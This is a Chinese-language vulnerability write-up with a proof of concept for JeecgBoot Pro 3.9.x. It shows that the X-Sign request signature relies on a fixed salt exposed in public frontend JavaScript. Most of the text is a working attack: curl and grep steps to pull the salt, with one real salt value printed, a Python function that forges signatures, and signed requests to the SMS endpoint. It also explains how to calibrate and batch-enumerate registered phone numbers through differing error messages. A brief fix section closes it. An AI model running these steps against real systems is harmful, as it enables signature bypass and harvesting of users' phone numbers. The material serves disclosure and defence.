# JeecgBoot Pro：X-Sign 签名盐硬编码在前端 → 验签可离线复算（/sys/sms 手机号枚举）

## 一、原理
JeecgBoot Pro 3.9.x 管理后台对部分接口（短信、登录等）施加 `X-Sign` 请求头校验，
但签名实现打包在**匿名可读**的前端文件里：

```
sign = MD5( JSON.stringify( 按键升序排列的请求参数 ) + "<FIXED_SALT>" ).toUpperCase()
```

- 固定盐直接写在 `getSign()` 里（已知实例：`dd05f1c54d63749eda95f9fa6d49v442a`，其它构建不同，需现场取）。
- 拦截器同时下发 `X-TIMESTAMP`（毫秒）与 `X-Version: v3`。
- 因此签名对匿名攻击者不是秘密：任何请求都能本地复算出合法 `X-Sign`。

## 二、前置条件
1. 目标为 JeecgBoot Pro 3.9.x（`GET /jeecgboot/v3/api-docs` 匿名 200 可快速确认构建与路径清单）。
2. 前端静态资源 `/js/js_signMd5Utils-<hash>.js` 匿名可读。
3. 零账号 / 零 Cookie / 零 Token。
4. 本机挂系统代理时：`curl --noproxy '*'`，python 用 `requests.Session().trust_env = False`。

## 三、复现步骤

### 1) 定位签名实现，取出盐
```bash
# 文件名带构建 hash，先从首页/主包 script 标签里取，不要猜
curl -sS -k --noproxy '*' "https://<HOST>/js/js_signMd5Utils-<hash>.js" -o sign.js
grep -Eo '[0-9a-f]{32,40}' sign.js
```
典型实现（要点）：`delete params._t` → 按键升序 → `JSON.stringify` → 拼盐 → MD5 → 大写。

### 2) 对照组：不带签名
```bash
curl -sS -k --noproxy '*' -X POST "https://<HOST>/jeecgboot/sys/sms?mobile=13800138000"
# {"message":"Sign签名校验失败，请求参数不完整！"}
```

### 3) 本地复算
```python
import hashlib, json
SALT = "<从 js 中取到的固定盐>"
def xsign(obj):
    s = json.dumps({k: obj[k] for k in sorted(obj)}, separators=(',', ':'))
    return hashlib.md5((s + SALT).encode()).hexdigest().upper()
```

### 4) 带签名请求
```bash
curl -sS -k --noproxy '*' -X POST "https://<HOST>/jeecgboot/sys/sms" \
  -H 'Content-Type: application/json' \
  -H "X-Sign: <复算值>" -H "X-TIMESTAMP: $(date +%s%3N)" -H 'X-Version: v3' \
  -d '{"mobile":"13800138000","smsmode":"0"}'
```

实测回显（实例）：
| 请求 | 响应 |
|---|---|
| 无 X-Sign | `{"message":"Sign签名校验失败，请求参数不完整！"}` |
| 自算 X-Sign，无 body | `400 Required request body is missing: ... LoginController.sms(JSONObject,HttpServletRequest)` |
| 自算 X-Sign + `{"mobile":"13800138000","smsmode":"0"}` | `{"code":500,"message":"该用户不存在或未绑定手机号"}` |
| 同上，`smsmode=1` | `{"message":"短信验证码发送失败,请稍后重试"}` |
| `/jeecgboot/sys/phoneLogin {"mobile":"13800138000","smscode":"123456"}` | `{"message":"该用户不存在，请注册"}` |

## 四、判据
- **签名绕过**：报错从「Sign签名校验失败」变成业务错误 / Spring 参数解析错误。
- **手机号 oracle**：同一请求对「已注册号 vs 随机号」文案二分（`该用户不存在或未绑定手机号` / `短信验证码发送失败`）。必须先打一个已知注册号校准语义，再批量枚举。

## 五、边界与失败原因
- 短信真正下发与否取决于目标短信通道；通道故障时只拿到存在性 oracle，不要据此断言可短信轰炸。
- 仍回签名错误：盐取自别的构建；参与签名的字段集合（URL query 是否合并、`_t` 是否剔除）与顺序不符；缺 `X-Version: v3` / `X-TIMESTAMP`。
- 返回 HTML 正文：路径错被 SPA 回落，或经代理拿到代理页 —— 这两类是假 200 的主要来源。
- `smsmode` 语义各实例可能不同，不做正负校准就批量跑会得到错误结论。

## 六、修复建议
1. 签名密钥移出前端，改服务端密钥 HMAC（每个用户/会话独立派生），不要用全局固定盐。
2. `X-TIMESTAMP` 做有效期与防重放校验（nonce 去重）。
3. 短信接口统一中性文案 + 图形/行为验证码 + 按账号/IP 限流。